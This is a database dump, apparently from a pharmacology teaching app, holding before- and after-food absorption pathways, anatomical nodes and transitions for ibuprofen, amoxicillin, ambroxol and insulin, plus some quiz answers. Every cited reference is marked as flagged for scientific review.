var-amox-intestine-after	node-amox-small-intestine	AFTER_FOOD	20.00	0.00	Total bioavailability (AUC) remains ~75–80%, but absorption rate is slowed.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.143413+05:30
var-amox-bloodstream-before	node-amox-bloodstream	BEFORE_FOOD	0.00	0.00	Peak serum level ~8.5 ug/mL achieved at 1.0–1.5 hours.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.143674+05:30
var-amox-bloodstream-after	node-amox-bloodstream	AFTER_FOOD	0.00	0.00	Tmax delayed to ~1.8 hours with lower, broader peak plateau.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.143914+05:30
var-amox-infected-before	node-amox-infected-tissues	BEFORE_FOOD	0.00	0.00	Time-dependent killing: efficacy correlates with time above minimum inhibitory concentration (T > MIC).	[Reference: Goodman & Gilman 14th Ed; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.144139+05:30
var-amox-infected-after	node-amox-infected-tissues	AFTER_FOOD	0.00	0.00	Broader plasma curve sustains effective tissue concentrations over dosing interval.	[Reference: Goodman & Gilman 14th Ed; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.144368+05:30
var-amox-mouth-after	node-amox-mouth	AFTER_FOOD	0.00	0.00	Swallowed with meal bolus without oral disintegration.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.141927+05:30
var-amox-esophagus-before	node-amox-esophagus	BEFORE_FOOD	0.00	0.00	Direct bolus transit in <10 seconds.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.142177+05:30
var-amox-esophagus-after	node-amox-esophagus	AFTER_FOOD	0.00	0.00	Unimpeded peristaltic transit into stomach.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.142407+05:30
var-amox-stomach-before	node-amox-stomach	BEFORE_FOOD	0.00	0.00	Rapid unhindered gastric emptying (~20 min).	[Reference: Westphal et al., Clin Pharmacokinet 1991; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.142671+05:30
var-amox-stomach-after	node-amox-stomach	AFTER_FOOD	150.00	0.00	Food presence delays gastric emptying rate (~50 min) without reducing total antibiotic absorption extent (AUC).	[Reference: Westphal et al., Clin Pharmacokinet 1991; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.142938+05:30
var-amox-intestine-before	node-amox-small-intestine	BEFORE_FOOD	0.00	0.00	Rapid uptake via proton-coupled oligopeptide transporter PEPT1.	[Reference: Bretschneider et al., J Med Chem 1999; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.14317+05:30
var-amb-esophagus-after	node-amb-esophagus	AFTER_FOOD	0.00	0.00	Smooth liquid transit into gastric fundus.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.146247+05:30
var-amb-stomach-before	node-amb-stomach	BEFORE_FOOD	0.00	0.00	Liquid empties substantially faster than solid tablets (~10 min).	[Reference: Malerba & Ragnoli, Expert Opin Drug Metab Toxicol 2008; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.146729+05:30
var-amb-stomach-after	node-amb-stomach	AFTER_FOOD	100.00	0.00	Gastric emptying moderately buffered by meal (~20 min), reducing any potential gastric intolerance.	[Reference: Malerba & Ragnoli, Expert Opin Drug Metab Toxicol 2008; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.1471+05:30
var-amb-intestine-before	node-amb-small-intestine	BEFORE_FOOD	0.00	0.00	Peak therapeutic plasma concentration onset.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.147437+05:30
var-amb-intestine-after	node-amb-small-intestine	AFTER_FOOD	15.00	0.00	Intestinal absorption proceeds completely with preserved ~79% bioavailability.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.147686+05:30
var-amb-bloodstream-before	node-amb-bloodstream	BEFORE_FOOD	0.00	0.00	Rapid tissue partition coefficient from blood into lungs.	[Reference: Malerba & Ragnoli, Expert Opin Drug Metab Toxicol 2008; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.148095+05:30
var-amb-bloodstream-after	node-amb-bloodstream	AFTER_FOOD	0.00	0.00	Steady plasma distribution with prolonged respiratory delivery.	[Reference: Malerba & Ragnoli, Expert Opin Drug Metab Toxicol 2008; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.148501+05:30
var-amb-respiratory-before	node-amb-respiratory-tissues	BEFORE_FOOD	0.00	0.00	Pulmonary concentration is up to 15 times higher than blood serum.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.148818+05:30
var-amb-respiratory-after	node-amb-respiratory-tissues	AFTER_FOOD	0.00	0.00	Effective bronchial concentration maintained across the full therapeutic cycle.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.149194+05:30
var-amb-liver-before	node-amb-liver	BEFORE_FOOD	0.00	0.00	Clean conversion into excretable polar metabolites via glucuronidation and CYP3A4.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.149468+05:30
var-amb-liver-after	node-amb-liver	AFTER_FOOD	0.00	0.00	Hepatic metabolism remains consistent with standard first-pass extraction.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.149975+05:30
var-amb-kidneys-before	node-amb-kidneys	BEFORE_FOOD	0.00	0.00	Safe urinary excretion over 24 hours (~10 hr elimination half-life).	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.150363+05:30
var-amb-kidneys-after	node-amb-kidneys	AFTER_FOOD	0.00	0.00	Metabolites excreted primarily as glucuronides in urine.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.150668+05:30
var-ins-site-before	node-ins-injection-site	BEFORE_FOOD	0.00	0.00	Administered 15-30 min before meals to synchronize peak insulin with postprandial glucose surge.	[Reference: Kang et al., Diabetes Care 1991; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.15108+05:30
var-amox-mouth-before	node-amox-mouth	BEFORE_FOOD	0.00	0.00	Quick esophageal transit.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.141654+05:30
var-amox-kidneys-before	node-amox-kidneys	BEFORE_FOOD	0.00	0.00	Rapid renal elimination; clearance can be prolonged competitively with probenecid.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.144602+05:30
var-amox-kidneys-after	node-amox-kidneys	AFTER_FOOD	0.00	0.00	Renal clearance proceeds normally over 6–8 hour elimination window.	[Reference: FDA Amoxil Label NDA 050542; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.144835+05:30
var-amb-mouth-before	node-amb-mouth	BEFORE_FOOD	0.00	0.00	Instant swallow without tablet disintegration requirement.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.145132+05:30
var-amb-mouth-after	node-amb-mouth	AFTER_FOOD	0.00	0.00	Syrup passes smoothly following meal intake.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.145466+05:30
var-amb-esophagus-before	node-amb-esophagus	BEFORE_FOOD	0.00	0.00	Rapid gravity-assisted flow into stomach.	[Reference: EMA SmPC Mucosolvan; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.145783+05:30
var-ins-site-after	node-ins-injection-site	AFTER_FOOD	0.00	0.00	Subcutaneous absorption proceeds independently of gastrointestinal contents.	[Reference: Kang et al., Diabetes Care 1991; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.151466+05:30
var-ins-blood-before	node-ins-bloodstream	BEFORE_FOOD	0.00	0.00	Rapid rise in circulating plasma insulin peaking at ~30–60 minutes.	[Reference: Goodman & Gilman 14th Ed; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.15181+05:30
var-ins-blood-after	node-ins-bloodstream	AFTER_FOOD	0.00	0.00	Circulating insulin rapidly clears postprandial glucose from blood.	[Reference: Goodman & Gilman 14th Ed; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.152189+05:30
var-ins-tissues-before	node-ins-body-tissues	BEFORE_FOOD	0.00	0.00	Prompt reduction in systemic blood glucose levels via GLUT4 translocation.	[Reference: Saltiel & Kahn, Nature 2001; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.152518+05:30
var-target-after	node-target-sites	AFTER_FOOD	0.00	0.00	Analgesic onset is delayed by ~1 hour due to broadened absorption, but therapeutic duration is sustained.	[Reference: FDA Motrin NDA 017463; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.140784+05:30
var-kidneys-before	node-kidneys	BEFORE_FOOD	0.00	0.00	Elimination half-life averages ~2 hours, with rapid metabolite excretion.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.141131+05:30
var-kidneys-after	node-kidneys	AFTER_FOOD	0.00	0.00	Renal clearance of metabolites proceeds steadily over normal 24-hour excretory cycle.	[Reference: Davies NM, Clin Pharmacokinet 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.141408+05:30
var-ins-tissues-after	node-ins-body-tissues	AFTER_FOOD	0.00	0.00	Suppresses postprandial hyperglycemia and facilitates cellular energy storage.	[Reference: Saltiel & Kahn, Nature 2001; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.15287+05:30
var-ins-liver-before	node-ins-liver	BEFORE_FOOD	0.00	0.00	Immediate downregulation of endogenous hepatic glucose output.	[Reference: Duckworth et al., Endocr Rev 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.153138+05:30
var-ins-liver-after	node-ins-liver	AFTER_FOOD	0.00	0.00	Stimulates glycogen synthase and blocks glycogenolysis and gluconeogenesis.	[Reference: Duckworth et al., Endocr Rev 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.153382+05:30
var-ins-kidneys-before	node-ins-kidneys	BEFORE_FOOD	0.00	0.00	Renal proximal tubular catabolism accounts for ~30–40% of systemic clearance.	[Reference: Duckworth et al., Endocr Rev 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.153621+05:30
var-ins-kidneys-after	node-ins-kidneys	AFTER_FOOD	0.00	0.00	Renal impairment significantly prolongs insulin half-life, requiring dose titration.	[Reference: Duckworth et al., Endocr Rev 1998; review_status: FLAGGED_FOR_SCIENTIFIC_REVIEW]	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.153865+05:30
\.


--
-- Data for Name: pathway_edges; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.pathway_edges (id, pathway_id, from_node_id, to_node_id, transition_description, transition_duration_minutes, created_at, updated_at) FROM stdin;
edge-ins-1-2	pathway-insulin-fasting	node-ins-injection-site	node-ins-bloodstream	Subcutaneous capillary entry bypassing GI tract and hepatic first pass	5.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.161737+05:30
edge-amox-1-2	pathway-amox-fasting	node-amox-mouth	node-amox-esophagus	Oral deglutition through oropharynx	0.50	2026-10-15 19:48:31.865302+05:30	2026-10-22 22:31:18.11272+05:30
edge-1-2	pathway-ibuprofen-fasting	node-oral-cavity	node-stomach	Esophageal deglutition peristalsis	0.10	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.155094+05:30
edge-2-3	pathway-ibuprofen-fasting	node-stomach	node-small-intestine	Pyloric sphincter gastroduodenal transfer	5.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.155467+05:30
edge-3-4	pathway-ibuprofen-fasting	node-small-intestine	node-liver	Mesenteric venous drainage into portal vein	10.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.156564+05:30
edge-4-5	pathway-ibuprofen-fasting	node-liver	node-bloodstream	Hepatic vein drainage into inferior vena cava	15.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.157073+05:30
edge-5-6	pathway-ibuprofen-fasting	node-bloodstream	node-target-sites	Arterial perfusion of peripheral inflamed tissues	20.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.157302+05:30
edge-6-7	pathway-ibuprofen-fasting	node-target-sites	node-kidneys	Systemic venous return and renal arterial filtration	60.00	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.157547+05:30
edge-amox-2-3	pathway-amox-fasting	node-amox-esophagus	node-amox-stomach	Lower esophageal sphincter transit into stomach	0.20	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.158059+05:30
edge-amox-3-4	pathway-amox-fasting	node-amox-stomach	node-amox-small-intestine	Gastric chyme transfer via pyloric sphincter	5.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.1583+05:30
edge-amox-4-5	pathway-amox-fasting	node-amox-small-intestine	node-amox-bloodstream	Enteral PEPT1 and transcellular uptake into mesenteric venules	10.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.158532+05:30
edge-amox-5-6	pathway-amox-fasting	node-amox-bloodstream	node-amox-infected-tissues	Systemic capillary extravasation into infection foci	15.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.158779+05:30
edge-amox-6-7	pathway-amox-fasting	node-amox-infected-tissues	node-amox-kidneys	Venous return and renal arterial delivery	60.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.159076+05:30
edge-amb-1-2	pathway-ambroxol-fasting	node-amb-mouth	node-amb-esophagus	Liquid swallowing through pharyngeal mucosa	0.10	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.159377+05:30
edge-amb-2-3	pathway-ambroxol-fasting	node-amb-esophagus	node-amb-stomach	Gravity-assisted flow into stomach	0.10	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.159686+05:30
edge-amb-3-4	pathway-ambroxol-fasting	node-amb-stomach	node-amb-small-intestine	Rapid liquid gastric emptying into duodenum	5.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.160098+05:30
edge-amb-4-5	pathway-ambroxol-fasting	node-amb-small-intestine	node-amb-bloodstream	Passive transcellular absorption into portal and systemic circulation	10.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.160517+05:30
edge-amb-5-6	pathway-ambroxol-fasting	node-amb-bloodstream	node-amb-respiratory-tissues	High-affinity pulmonary tissue partitioning	15.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.160938+05:30
edge-amb-6-7	pathway-ambroxol-fasting	node-amb-respiratory-tissues	node-amb-liver	Systemic circulation delivery to hepatic lobules	30.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.161237+05:30
edge-amb-7-8	pathway-ambroxol-fasting	node-amb-liver	node-amb-kidneys	Renal arterial transport of glucuronide and polar metabolites	60.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.161491+05:30
edge-ins-2-3	pathway-insulin-fasting	node-ins-bloodstream	node-ins-body-tissues	Microvascular capillary diffusion to skeletal muscle and adipose tissue	10.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.161979+05:30
edge-ins-3-4	pathway-insulin-fasting	node-ins-body-tissues	node-ins-liver	Hepatic artery delivery to liver insulin receptors and IDE clearance	10.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.162217+05:30
edge-ins-4-5	pathway-insulin-fasting	node-ins-liver	node-ins-kidneys	Renal filtration and proximal tubular degradation	15.00	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.162498+05:30
\.


--
-- Data for Name: pathway_nodes; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.pathway_nodes (id, pathway_id, node_order, name, anatomical_location, organ_system, estimated_time_minutes, camera_focus_x, camera_focus_y, camera_focus_z, created_at, updated_at) FROM stdin;
node-amox-mouth	pathway-amox-fasting	1	Mouth	Oral Ingestion	Upper Digestive System	1.00	0.000	2.500	1.000	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.095568+05:30
node-amox-esophagus	pathway-amox-fasting	2	Esophagus	Esophageal Transit	Upper Digestive System	1.00	0.000	2.100	1.000	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.095942+05:30
node-amox-stomach	pathway-amox-fasting	3	Stomach	Gastric Capsule Dissolution	Gastrointestinal System	20.00	-0.500	1.200	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.096378+05:30
node-amox-small-intestine	pathway-amox-fasting	4	Small Intestine	Duodenal & Jejunal Enterocyte Absorption	Gastrointestinal System	45.00	0.000	0.000	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.09683+05:30
node-amox-bloodstream	pathway-amox-fasting	5	Bloodstream	Systemic Distribution & Plasma Free Fraction	Cardiovascular System	30.00	0.400	1.400	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.097267+05:30
node-amox-infected-tissues	pathway-amox-fasting	6	Infected Tissues	Target Bacterial Infection Foci	Target Organs / Systemic Tissue	60.00	0.000	0.800	0.200	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.097606+05:30
node-amox-kidneys	pathway-amox-fasting	7	Kidneys	Renal Clearance & Tubular Secretion	Renal Excretory System	60.00	0.000	0.800	0.200	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.097938+05:30
node-amb-mouth	pathway-ambroxol-fasting	1	Mouth	Oral Liquid Intake	Upper Digestive System	1.00	0.000	2.500	1.000	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.098243+05:30
node-amb-esophagus	pathway-ambroxol-fasting	2	Esophagus	Esophageal Transit	Upper Digestive System	1.00	0.000	2.100	1.000	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.098533+05:30
node-amb-stomach	pathway-ambroxol-fasting	3	Stomach	Gastric Transit	Gastrointestinal System	10.00	-0.500	1.200	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.098789+05:30
node-oral-cavity	pathway-ibuprofen-fasting	1	Mouth	Oral Cavity Ingestion & Deglutition	Upper Digestive System	1.00	0.000	2.500	1.000	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.093407+05:30
node-stomach	pathway-ibuprofen-fasting	2	Stomach	Gastric Breakdown & Disintegration	Gastrointestinal System	15.00	-0.500	1.200	0.800	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.093972+05:30
node-small-intestine	pathway-ibuprofen-fasting	3	Small Intestine	Duodenum & Jejunum Absorption	Lower Gastrointestinal System	30.00	0.200	0.200	0.500	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.094253+05:30
node-liver	pathway-ibuprofen-fasting	4	Liver	First Pass Hepatic Metabolism	Hepatic System	20.00	0.800	0.900	0.600	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.094518+05:30
node-bloodstream	pathway-ibuprofen-fasting	5	Bloodstream	Plasma Protein Binding & Circulation	Circulatory Vascular System	45.00	0.000	1.800	0.200	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.094774+05:30
node-target-sites	pathway-ibuprofen-fasting	6	Target Sites	Peripheral Inflammation & COX Inhibition	Target Nociceptor & Peripheral Tissue	60.00	0.000	1.500	0.200	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.095035+05:30
node-kidneys	pathway-ibuprofen-fasting	7	Kidneys	Renal Filtration & Clearance	Renal Excretory System	120.00	0.000	0.800	0.200	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.095317+05:30
node-amb-small-intestine	pathway-ambroxol-fasting	4	Small Intestine	Enteral Absorption	Gastrointestinal System	30.00	0.000	0.000	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.099292+05:30
node-amb-bloodstream	pathway-ambroxol-fasting	5	Bloodstream	Plasma Distribution & Protein Binding	Cardiovascular System	30.00	0.400	1.400	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.099739+05:30
node-amb-respiratory-tissues	pathway-ambroxol-fasting	6	Respiratory Tissues	Bronchial Mucosa & Alveolar Epithelium	Respiratory System	90.00	0.300	1.800	0.900	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.100215+05:30
node-amb-liver	pathway-ambroxol-fasting	7	Liver	Hepatic Glucuronidation	Hepatic System	60.00	0.500	1.100	0.600	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.10065+05:30
node-amb-kidneys	pathway-ambroxol-fasting	8	Kidneys	Renal Elimination	Renal Excretory System	120.00	0.000	0.800	0.200	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.101067+05:30
node-ins-injection-site	pathway-insulin-fasting	1	Injection Site	Subcutaneous Adipose Tissue	Integumentary & Subcutaneous Depot	10.00	-0.600	0.500	0.500	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.101528+05:30
node-ins-bloodstream	pathway-insulin-fasting	2	Bloodstream	Systemic Microcirculation & Plasma Delivery	Cardiovascular System	15.00	0.400	1.400	0.800	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.101923+05:30
node-ins-body-tissues	pathway-insulin-fasting	3	Body Tissues	Skeletal Muscle & Adipose Target Receptors	Peripheral Metabolic Tissues	45.00	0.000	0.200	0.500	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.10221+05:30
node-ins-liver	pathway-insulin-fasting	4	Liver	Hepatic Insulin Receptors & Clearance	Hepatic System	20.00	0.500	1.100	0.600	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.102484+05:30
node-ins-kidneys	pathway-insulin-fasting	5	Kidneys	Renal Glomerular Filtration & Degradation	Renal Excretory System	30.00	0.000	0.800	0.200	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.102742+05:30
\.


--
-- Data for Name: pathway_variations; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.pathway_variations (id, pathway_id, condition, name, description, created_at, updated_at) FROM stdin;
pvar-amb-after	pathway-ambroxol-fasting	AFTER_FOOD	Ambroxol Syrup Secretolytic Pathway (After Food)	Syrup gastric transit moderately buffered by meal, maintaining total mucolytic therapeutic efficacy.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.092297+05:30
pvar-ins-before	pathway-insulin-fasting	BEFORE_FOOD	Subcutaneous Insulin Parenteral Pathway (Preprandial Administration)	Administered 15-30 min before meals to synchronize peak circulating insulin with enteral glucose absorption.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.092552+05:30
pvar-ins-after	pathway-insulin-fasting	AFTER_FOOD	Subcutaneous Insulin Parenteral Pathway (Postprandial Response)	Parenteral absorption profile operates independently of gastrointestinal contents, countering postprandial glycemic excursions.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.092785+05:30
pvar-ibup-before	pathway-ibuprofen-fasting	BEFORE_FOOD	Oral Absorption Pathway (Fasting / Before Food)	Rapid gastric emptying and accelerated small intestinal passive transcellular absorption.	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.090467+05:30
pvar-ibup-after	pathway-ibuprofen-fasting	AFTER_FOOD	Oral Absorption Pathway (Fed State / After Food)	Delayed gastric emptying leading to broadened absorption window and delayed peak plasma concentration.	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.091072+05:30
pvar-amox-before	pathway-amox-fasting	BEFORE_FOOD	Amoxicillin Oral Absorption Pathway (Fasting / Before Food)	Rapid unhindered gastric emptying and peak uptake via proton-coupled oligopeptide transporter PEPT1.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.09141+05:30
pvar-amox-after	pathway-amox-fasting	AFTER_FOOD	Amoxicillin Oral Absorption Pathway (After Food)	Food delays gastric emptying but total antibiotic absorption AUC remains unchanged.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.09169+05:30
pvar-amb-before	pathway-ambroxol-fasting	BEFORE_FOOD	Ambroxol Syrup Secretolytic Pathway (Fasting / Before Food)	Direct liquid oral deglutition without solid disintegration, leading to fast absorption.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.091965+05:30
\.


--
-- Data for Name: pathways; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.pathways (id, drug_id, name, description, created_at, updated_at) FROM stdin;
pathway-ibuprofen-fasting	drug-ibuprofen-001	Oral Absorption Pathway	Standard oral absorption and systemic pharmacokinetics pathway.	2026-10-15 17:05:17.135613+05:30	2026-10-22 21:23:26.085231+05:30
pathway-amox-fasting	drug-amoxicillin-002	Amoxicillin Oral Absorption Pathway	Rapid gastric capsule shell dissolution with saturable transcellular small intestinal absorption.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.085883+05:30
pathway-ambroxol-fasting	drug-ambroxol-003	Ambroxol Syrup Secretolytic Pathway	Rapid liquid oral deglutition, rapid small intestinal absorption, high bronchial tissue affinity.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.086328+05:30
pathway-insulin-fasting	drug-insulin-004	Subcutaneous Insulin Parenteral Pathway	Direct subcutaneous adipose depot dissolution, rapid capillary entry bypassing GI tract and hepatic first-pass.	2026-10-15 19:48:31.865302+05:30	2026-10-22 21:23:26.086994+05:30
\.


--
-- Data for Name: quiz_attempt_answers; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.quiz_attempt_answers (id, attempt_id, question_id, selected_option_id, is_correct, created_at) FROM stdin;
ans-1792115982915-kx3xk4	attempt-1792115982888-ah43xh	q1	opt1-a	f	2026-10-16 07:29:42.888476+05:30
ans-1792118986932-g9rrsk	attempt-1792118986874-82rfzb	q1	opt1-b	t	2026-10-16 08:19:46.875951+05:30
ans-1792118986936-w3u8gk	attempt-1792118986874-82rfzb	q2	opt2-a	f	2026-10-16 08:19:46.875951+05:30
ans-1792118986937-ydkcnu	attempt-1792118986874-82rfzb	q3	opt3-b	f	2026-10-16 08:19:46.875951+05:30
ans-1792118986937-uj7cht	attempt-1792118986874-82rfzb	q4	opt4-a	t	2026-10-16 08:19:46.875951+05:30
ans-1792118986938-2z1sbk	attempt-1792118986874-82rfzb	q5	opt5-d	f	2026-10-16 08:19:46.875951+05:30
ans-1792604906694-b6j236	attempt-1792604906588-3nw5ue	q1	opt1-a	f	2026-10-21 23:18:26.590426+05:30
ans-1792604906708-o1121c	attempt-1792604906588-3nw5ue	q2	opt2-b	t	2026-10-21 23:18:26.590426+05:30
